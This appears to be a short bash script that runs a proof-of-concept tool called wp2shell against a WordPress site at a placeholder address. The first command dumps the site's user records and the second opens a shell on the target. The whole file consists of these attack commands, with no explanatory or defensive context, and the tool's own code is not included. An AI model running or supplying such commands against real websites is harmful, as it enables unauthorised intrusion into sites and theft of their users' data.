#!/bin/bash
python3 ~/wp2shell-poc/wp2shell.py read https://target.example.org --preset users
python3 -m wp2shell.cli shell https://target.example.org
